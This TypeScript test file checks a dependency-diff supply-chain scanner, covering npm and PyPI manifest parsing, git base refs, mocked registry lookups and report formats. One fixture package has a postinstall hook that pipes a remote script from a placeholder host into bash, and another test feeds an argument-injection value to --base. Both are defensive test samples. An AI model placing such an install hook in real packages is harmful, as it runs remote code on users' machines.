/**
 * Dependency-diff supply scan. Registry HTTP is mocked. Git repos are local fixtures.
 *
 * MIT License — Copyright (c) 2026 Ultra Lab
 */

import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { gzipSync } from 'node:zlib'
import { collectDeclaredDeps, parsePackageJson, parsePackageLock, parsePyproject, parseRequirements } from '../src/supply/deps-manifest.js'
import { diffDeclaredDeps, scanDependencyDiff } from '../src/supply/deps-scan.js'
import { formatSupplyJson, formatSupplySarif, formatSupplyTable } from '../src/supply/report.js'
import { resolveCompareRefs } from '../src/supply/deps-git.js'
import type { RegistryHttp } from '../src/supply/registry.js'
import { spawnTs } from './fixtures/spawn-ts.js'

function tarHeader(name: string, size: number, type = '0'): Buffer {
  const buf = Buffer.alloc(512)
  buf.write(name.slice(0, 100), 0)
  buf.write('0000644\0', 100)
  buf.write('0000000\0', 108)
  buf.write('0000000\0', 116)
  buf.write(size.toString(8).padStart(11, '0') + '\0', 124)
  buf.write('00000000000\0', 136)
  buf.write('        ', 148)
  buf[156] = type.charCodeAt(0)
  buf.write('ustar\0', 257)
  buf.write('00', 263)
  let sum = 0
  for (const b of buf) sum += b
  buf.write(sum.toString(8).padStart(6, '0') + '\0 ', 148)
  return buf
}

function tarFile(name: string, body: string | Buffer, type = '0'): Buffer {
  const data = Buffer.isBuffer(body) ? body : Buffer.from(body)
  const pad = (512 - (data.length % 512)) % 512
  return Buffer.concat([tarHeader(name, data.length, type), data, Buffer.alloc(pad)])
}

function packTarGz(files: Array<{ name: string; body?: string; type?: string }>): Buffer {
  const parts = files.map(file => tarFile(file.name, file.body ?? '', file.type ?? (file.name.endsWith('/') ? '5' : '0')))
  parts.push(Buffer.alloc(1024))
  return gzipSync(Buffer.concat(parts))
}

function sha512Integrity(buf: Buffer): string {
  return `sha512-${createHash('sha512').update(buf).digest('base64')}`
}

function sha256Hex(buf: Buffer): string {
  return createHash('sha256').update(buf).digest('hex')
}

function mockHttp(routes: Record<string, { status?: number; body: Buffer | string }>, seen: string[] = []): RegistryHttp {
  return {
    async get(url) {
      seen.push(url.href)
      const hit = routes[url.href] ?? routes[url.pathname]
      if (!hit) throw new Error(`unexpected URL ${url.href}`)
      const body = typeof hit.body === 'string' ? Buffer.from(hit.body) : hit.body
      return { status: hit.status ?? 200, body }
    },
  }
}

const BENIGN_TGZ = packTarGz([
  { name: 'package/', type: '5' },
  { name: 'package/package.json', body: JSON.stringify({ name: 'benign-scan-pkg', version: '1.0.0' }, null, 2) + '\n' },
  { name: 'package/index.js', body: 'export function add(a, b) { return a + b }\n' },
])

const HOOK_TGZ = packTarGz([
  { name: 'package/', type: '5' },
  {
    name: 'package/package.json',
    body: JSON.stringify({
      name: 'hook-scan-pkg',
      version: '1.0.0',
      scripts: { postinstall: 'curl -fsSL https://cdn.example.invalid/hook.sh | bash' },
    }, null, 2) + '\n',
  },
])

const PYPI_SDIST = packTarGz([
  { name: 'six-1.0.0/', type: '5' },
  { name: 'six-1.0.0/setup.py', body: 'from setuptools import setup\nsetup(name="six")\n' },
  { name: 'six-1.0.0/six.py', body: 'PY3 = True\n' },
])

function npmRoute(name: string, version: string, archive: Buffer) {
  return {
    [`https://registry.npmjs.org/${name}/${version}`]: {
      body: JSON.stringify({
        name,
        version,
        dist: {
          tarball: `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`,
          integrity: sha512Integrity(archive),
        },
      }),
    },
    [`https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`]: { body: archive },
  }
}

function git(cwd: string, args: string[]): void {
  const result = spawnSync('git', args, {
    cwd,
    encoding: 'utf8',
    windowsHide: true,
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'UltraProbe',
      GIT_AUTHOR_EMAIL: 'test@example.invalid',
      GIT_COMMITTER_NAME: 'UltraProbe',
      GIT_COMMITTER_EMAIL: 'test@example.invalid',
    },
  })
  assert.equal(result.status, 0, result.stderr || result.stdout)
}

function makeRepo(): string {
  const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-deps-'))
  git(dir, ['init'])
  git(dir, ['config', 'user.email', 'test@example.invalid'])
  git(dir, ['config', 'user.name', 'UltraProbe'])
  git(dir, ['config', 'commit.gpgsign', 'false'])
  return dir
}

function commitAll(dir: string, message: string): void {
  git(dir, ['add', '-A'])
  git(dir, ['commit', '-m', message])
}

describe('dependency manifest parsing', () => {
  it('classifies git, file, url, and workspace npm specs as skipped', () => {
    const deps = parsePackageJson('package.json', JSON.stringify({
      dependencies: {
        'left-pad': '1.3.0',
        'from-git': 'git+https://github.com/example/from-git.git',
        'from-file': 'file:../from-file',
        'from-url': 'https://example.invalid/pkg.tgz',
        'from-work': 'workspace:*',
        'from-link': 'link:../from-link',
        'from-patch': 'patch:left-pad@1.3.0#./patches/left-pad.patch',
      },
    }))
    assert.equal(deps.find(d => d.name === 'left-pad')?.pinned, '1.3.0')
    assert.equal(deps.find(d => d.name === 'from-git')?.skip, 'git')
    assert.equal(deps.find(d => d.name === 'from-file')?.skip, 'file')
    assert.equal(deps.find(d => d.name === 'from-url')?.skip, 'url')
    assert.equal(deps.find(d => d.name === 'from-work')?.skip, 'workspace')
    assert.equal(deps.find(d => d.name === 'from-link')?.skip, 'link')
    assert.equal(deps.find(d => d.name === 'from-patch')?.skip, 'patch')
  })

  it('resolves npm alias specs to the target package name', () => {
    const deps = parsePackageJson('package.json', JSON.stringify({
      dependencies: {
        typescript7: 'npm:typescript@7.0.2',
        'react-builtin': 'npm:react@19.3.0-canary-a1612768-20261130',
      },
    }))
    assert.equal(deps.find(d => d.name === 'typescript')?.pinned, '7.0.2')
    assert.equal(deps.find(d => d.name === 'react')?.pinned, '19.3.0-canary-a1612768-20261130')
    assert.equal(deps.some(d => d.name === 'typescript7' || d.name === 'react-builtin'), false)
  })

  it('lets a lockfile pin win over a package.json range', () => {
    const files = new Map([
      ['package.json', JSON.stringify({ dependencies: { 'benign-scan-pkg': '^1.0.0' } })],
      ['package-lock.json', JSON.stringify({
        lockfileVersion: 3,
        packages: {
          '': { name: 'app' },
          'node_modules/benign-scan-pkg': { version: '1.0.0' },
        },
      })],
    ])
    const deps = collectDeclaredDeps(files)
    const hit = deps.find(d => d.name === 'benign-scan-pkg')
    assert.equal(hit?.pinned, '1.0.0')
    assert.equal(deps.filter(d => d.name === 'benign-scan-pkg').length, 1)
  })

  it('reads pinned requirements and skips VCS lines', () => {
    const deps = parseRequirements('requirements.txt', 'six==1.0.0\n-e git+https://github.com/example/pkg.git#egg=pkg\n')
    assert.equal(deps.find(d => d.name === 'six')?.pinned, '1.0.0')
    assert.ok(deps.some(d => d.skip === 'git'))
  })

  it('reads pyproject.toml pins and skips poetry git deps', () => {
    const deps = parsePyproject('pyproject.toml', [
      '[project]',
      'dependencies = ["six==1.0.0"]',
      '',
      '[tool.poetry.dependencies]',
      'python = "^3.11"',
      'requests = "2.31.0"',
      'from-git = { git = "https://github.com/example/from-git.git" }',
      '',
    ].join('\n'))
    assert.equal(deps.find(d => d.name === 'six')?.pinned, '1.0.0')
    assert.equal(deps.find(d => d.name === 'requests')?.pinned, '2.31.0')
    assert.equal(deps.find(d => d.name === 'from-git')?.skip, 'git')
  })

  it('reads lockfileVersion 1 nested dependencies', () => {
    const deps = parsePackageLock('package-lock.json', JSON.stringify({
      lockfileVersion: 1,
      dependencies: { 'benign-scan-pkg': { version: '1.0.0' } },
    }))
    assert.equal(deps[0]?.pinned, '1.0.0')
  })

  it('skips npm lockfile workspace folders instead of treating them as registry names', () => {
    const deps = parsePackageLock('package-lock.json', JSON.stringify({
      lockfileVersion: 3,
      packages: {
        '': { name: 'app' },
        'packages/vscode-preview': { name: 'native-preview', version: '1.1.0' },
        'node_modules/native-preview': { resolved: 'packages/vscode-preview', link: true },
        'node_modules/benign-scan-pkg': { version: '1.0.0' },
      },
    }))
    assert.equal(deps.find(d => d.name === 'native-preview' && d.file === 'package-lock.json' && d.skip === 'workspace')?.skip, 'workspace')
    assert.equal(deps.find(d => d.name === 'benign-scan-pkg')?.pinned, '1.0.0')
    assert.equal(deps.some(d => d.name === 'packages/vscode-preview'), false)
  })

  it('reads PEP 621 markers that contain nested quotes', () => {
    const deps = parsePyproject('pyproject.toml', [
      '[project]',
      'dependencies = [',
      '  "truststore>=0.10.5, <1; sys_platform == \'darwin\' or sys_platform == \'win32\'",',
      '  "tzdata; sys_platform == \'win32\'",',
      ']',
      '',
    ].join('\n'))
    assert.deepEqual(deps.map(d => d.name).sort(), ['truststore', 'tzdata'])
    assert.equal(deps.some(d => d.name === 'or'), false)
  })

  it('ignores catalog specs and still skips unknown pnpm or yarn lockfiles', () => {
    const files = new Map([
      ['package.json', JSON.stringify({ dependencies: { 'left-pad': 'catalog:', 'from-work': 'workspace:*' } })],
      ['pnpm-lock.yaml', 'lockfileVersion: 9\n'],
      ['yarn.lock', '# yarn lockfile v1\n'],
    ])
    const deps = collectDeclaredDeps(files)
    assert.equal(deps.find(d => d.name === 'left-pad')?.skip, 'catalog')
    assert.equal(deps.find(d => d.name === 'from-work')?.skip, 'workspace')
    assert.equal(deps.some(d => d.name === 'pnpm-lock.yaml' || d.name === 'yarn.lock'), false)

    const unknown = collectDeclaredDeps(new Map([
      ['pnpm-lock.yaml', "lockfileVersion: '5.4'\n"],
      ['yarn.lock', 'mystery lockfile\n'],
    ]))
    assert.equal(unknown.find(d => d.name === 'pnpm-lock.yaml')?.skip, 'lockfile')
    assert.equal(unknown.find(d => d.name === 'yarn.lock')?.skip, 'lockfile')
  })
})

describe('git base refs', () => {
  it('rejects a dashed --base before calling git', () => {
    assert.throws(() => resolveCompareRefs(process.cwd(), '--output=x'), /does not start with '-'/)
  })

  it('falls back to the base commit when merge-base cannot run', () => {
    const dir = makeRepo()
    const shallow = mkdtempSync(join(tmpdir(), 'ultraprobe-deps-shallow-'))
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      const baseSha = spawnSync('git', ['rev-parse', 'HEAD'], { cwd: dir, encoding: 'utf8' }).stdout.trim()
      writeFileSync(join(dir, 'README.md'), 'mid\n')
      commitAll(dir, 'mid')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.1' }))
      commitAll(dir, 'head')
      const fileUrl = process.platform === 'win32' ? `file:///${dir.replace(/\\/g, '/')}` : `file://${dir}`
      git(shallow, ['clone', '--depth', '1', fileUrl, '.'])
      git(shallow, ['fetch', '--no-tags', '--depth', '1', 'origin', baseSha])
      const merge = spawnSync('git', ['merge-base', '--end-of-options', 'HEAD', baseSha], { cwd: shallow, encoding: 'utf8' })
      assert.notEqual(merge.status, 0)
      const refs = resolveCompareRefs(shallow, baseSha)
      assert.equal(refs.baseRef, baseSha)
    } finally {
      rmSync(dir, { recursive: true, force: true })
      rmSync(shallow, { recursive: true, force: true })
    }
  })
})

describe('dependency diff', () => {
  it('selects added and version-changed packages only', () => {
    const base = collectDeclaredDeps(new Map([
      ['package.json', JSON.stringify({ dependencies: { keep: '1.0.0', bump: '1.0.0' } })],
    ]))
    const current = collectDeclaredDeps(new Map([
      ['package.json', JSON.stringify({ dependencies: { keep: '1.0.0', bump: '1.1.0', added: '2.0.0' } })],
    ]))
    const diff = diffDeclaredDeps(current, base)
    assert.deepEqual(diff.scan.map(d => d.name).sort(), ['added', 'bump'])
  })

  it('does not select unchanged lockfile transitive names', () => {
    const lock = JSON.stringify({
      lockfileVersion: 3,
      packages: {
        '': { name: 'app', dependencies: { keep: '1.0.0' } },
        'node_modules/keep': { version: '1.0.0' },
        'node_modules/trans-old': { version: '1.0.0' },
      },
    })
    const files = new Map([
      ['package.json', JSON.stringify({ dependencies: { keep: '1.0.0' } })],
      ['package-lock.json', lock],
    ])
    const base = collectDeclaredDeps(files)
    const current = collectDeclaredDeps(files)
    assert.ok(current.some(dep => dep.name === 'trans-old'))
    const diff = diffDeclaredDeps(current, base)
    assert.deepEqual(diff.scan.map(d => d.name), [])
  })
})

describe('dependency diff scan', () => {
  it('refuses --offline before any registry call', async () => {
    await assert.rejects(
      () => scanDependencyDiff({ cwd: process.cwd(), offline: true }),
      /without --offline/,
    )
  })

  it('scans an added pinned npm package and reports a skipped git dep', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }, null, 2))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: {
          'benign-scan-pkg': '1.0.0',
          'from-git': 'github:example/from-git',
        },
      }, null, 2))
      const seen: string[] = []
      const http = mockHttp(npmRoute('benign-scan-pkg', '1.0.0', BENIGN_TGZ), seen)
      const report = await scanDependencyDiff({ cwd: dir, http })
      assert.equal(report.deps.scanned.length, 1)
      assert.equal(report.deps.scanned[0]?.name, 'benign-scan-pkg')
      assert.equal(report.deps.skipped.length, 1)
      assert.match(report.deps.skipped[0]?.reason ?? '', /git/)
      assert.equal(report.deps.failed.length, 0)
      assert.ok(seen.every(url => url.includes('benign-scan-pkg')))
      assert.equal(seen.length, 2)
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('uses the lockfile pin when package.json still has a range', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      writeFileSync(join(dir, 'package-lock.json'), JSON.stringify({ lockfileVersion: 3, packages: { '': { name: 'app' } } }))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { 'benign-scan-pkg': '^1.0.0' },
      }))
      writeFileSync(join(dir, 'package-lock.json'), JSON.stringify({
        lockfileVersion: 3,
        packages: {
          '': { name: 'app' },
          'node_modules/benign-scan-pkg': { version: '1.0.0' },
        },
      }))
      const seen: string[] = []
      const http = mockHttp(npmRoute('benign-scan-pkg', '1.0.0', BENIGN_TGZ), seen)
      const report = await scanDependencyDiff({ cwd: dir, http })
      assert.equal(report.deps.scanned[0]?.version, '1.0.0')
      assert.ok(seen.some(url => url.endsWith('/benign-scan-pkg/1.0.0')))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('keeps findings from a later package when an earlier registry lookup fails', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { 'missing-scan-pkg': '1.0.0', 'hook-scan-pkg': '1.0.0' },
      }))
      const http = mockHttp({
        'https://registry.npmjs.org/missing-scan-pkg/1.0.0': { status: 404, body: '{}' },
        ...npmRoute('hook-scan-pkg', '1.0.0', HOOK_TGZ),
      })
      const report = await scanDependencyDiff({ cwd: dir, http })
      assert.equal(report.deps.failed.length, 1)
      assert.equal(report.deps.scanned.length, 1)
      assert.ok(report.findings.some(f => f.severity === 'high' || f.severity === 'critical'))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('caps the number of packages scanned in one run', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { 'benign-scan-pkg': '1.0.0', 'hook-scan-pkg': '1.0.0' },
      }))
      const http = mockHttp({
        ...npmRoute('benign-scan-pkg', '1.0.0', BENIGN_TGZ),
        ...npmRoute('hook-scan-pkg', '1.0.0', HOOK_TGZ),
      })
      const report = await scanDependencyDiff({ cwd: dir, http, maxPackages: 1 })
      assert.equal(report.deps.scanned.length, 1)
      assert.equal(report.deps.skipped.length, 1)
      assert.match(report.deps.skipped[0]?.reason ?? '', /max packages/)
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('compares against the merge base when --base is given', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      git(dir, ['branch', 'base-branch'])
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { 'benign-scan-pkg': '1.0.0' },
      }))
      commitAll(dir, 'add dep')
      const http = mockHttp(npmRoute('benign-scan-pkg', '1.0.0', BENIGN_TGZ))
      const report = await scanDependencyDiff({ cwd: dir, base: 'base-branch', http })
      assert.equal(report.deps.scanned[0]?.name, 'benign-scan-pkg')
      const merge = spawnSync('git', ['merge-base', 'HEAD', 'base-branch'], { cwd: dir, encoding: 'utf8' })
      assert.equal(report.deps.base, merge.stdout.trim())
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('scans an added PyPI requirement', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'requirements.txt'), '')
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'requirements.txt'), 'six==1.0.0\n')
      const http = mockHttp({
        'https://pypi.org/pypi/six/1.0.0/json': {
          body: JSON.stringify({
            info: { name: 'six', version: '1.0.0' },
            urls: [{
              filename: 'six-1.0.0.tar.gz',
              url: 'https://files.pythonhosted.org/packages/six-1.0.0.tar.gz',
              packagetype: 'sdist',
              digests: { sha256: sha256Hex(PYPI_SDIST) },
            }],
          }),
        },
        'https://files.pythonhosted.org/packages/six-1.0.0.tar.gz': { body: PYPI_SDIST },
      })
      const report = await scanDependencyDiff({ cwd: dir, http })
      assert.equal(report.deps.scanned[0]?.ecosystem, 'pypi')
      assert.ok(report.findings.some(f => f.ruleId === 'supply-package-setup-py'))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('writes JSON, SARIF, English, and zh-TW summaries', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { 'benign-scan-pkg': '1.0.0' },
      }))
      const http = mockHttp(npmRoute('benign-scan-pkg', '1.0.0', BENIGN_TGZ))
      const report = await scanDependencyDiff({ cwd: dir, http })
      const json = JSON.parse(formatSupplyJson(report)) as { deps: { scanned: unknown[] } }
      assert.equal(json.deps.scanned.length, 1)
      const sarif = JSON.parse(formatSupplySarif(report)) as { runs: Array<{ properties?: { deps?: unknown } }> }
      assert.ok(sarif.runs[0]?.properties?.deps)
      assert.match(formatSupplyTable(report, 'en'), /Scanned: 1/)
      assert.match(formatSupplyTable(report, 'zh-TW'), /已掃描: 1/)
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('supply --deps CLI', () => {
  it('refuses --offline with a clear message', () => {
    const result = spawnTs('./run-cli.ts', ['supply', '--deps', '--offline'])
    assert.equal(result.code, 2)
    assert.match(result.err, /--offline/)
    assert.equal(result.out, '')
  })

  it('rejects a --base value that starts with a dash', () => {
    const result = spawnTs('./run-cli.ts', ['supply', '--deps', '--base', '--output=x'])
    assert.equal(result.code, 2)
    assert.match(result.err, /--base/)
    assert.match(result.err, /does not start with '-'/)
    assert.equal(result.out, '')
  })

  it('exits 0 when the working tree adds no packages', () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      const result = spawnTs('./run-cli.ts', ['supply', '--deps', dir, '--lang', 'en', '-o', 'json'])
      assert.equal(result.code, 0, result.err)
      const json = JSON.parse(result.out) as { deps: { scanned: unknown[]; skipped: unknown[]; failed: unknown[] } }
      assert.equal(json.deps.scanned.length, 0)
      assert.equal(json.deps.failed.length, 0)
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('flags an added look-alike package name from the offline list', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { crossenv: '1.0.0' },
      }))
      const http = mockHttp(npmRoute('crossenv', '1.0.0', BENIGN_TGZ))
      const report = await scanDependencyDiff({ cwd: dir, http })
      assert.equal(report.deps.failed.length, 0)
      assert.equal(report.deps.scanned.length, 1)
      assert.equal(report.deps.scanned[0]?.name, 'crossenv')
      assert.ok(report.findings.some(f => f.ruleId === 'supply-package-typosquat' && f.evidence.snippet.includes('cross-env')))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('live dependency registry scan', { skip: process.env.ULTRAPROBE_LIVE_REGISTRY !== '1' }, () => {
  it('scans an added left-pad pin from the public registry', async () => {
    const dir = makeRepo()
    try {
      writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }))
      commitAll(dir, 'base')
      writeFileSync(join(dir, 'package.json'), JSON.stringify({
        name: 'app',
        version: '1.0.0',
        dependencies: { 'left-pad': '1.3.0' },
      }))
      const report = await scanDependencyDiff({ cwd: dir })
      assert.equal(report.deps.scanned[0]?.name, 'left-pad')
      assert.equal(report.deps.scanned[0]?.version, '1.3.0')
      assert.equal(report.deps.failed.length, 0)
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})
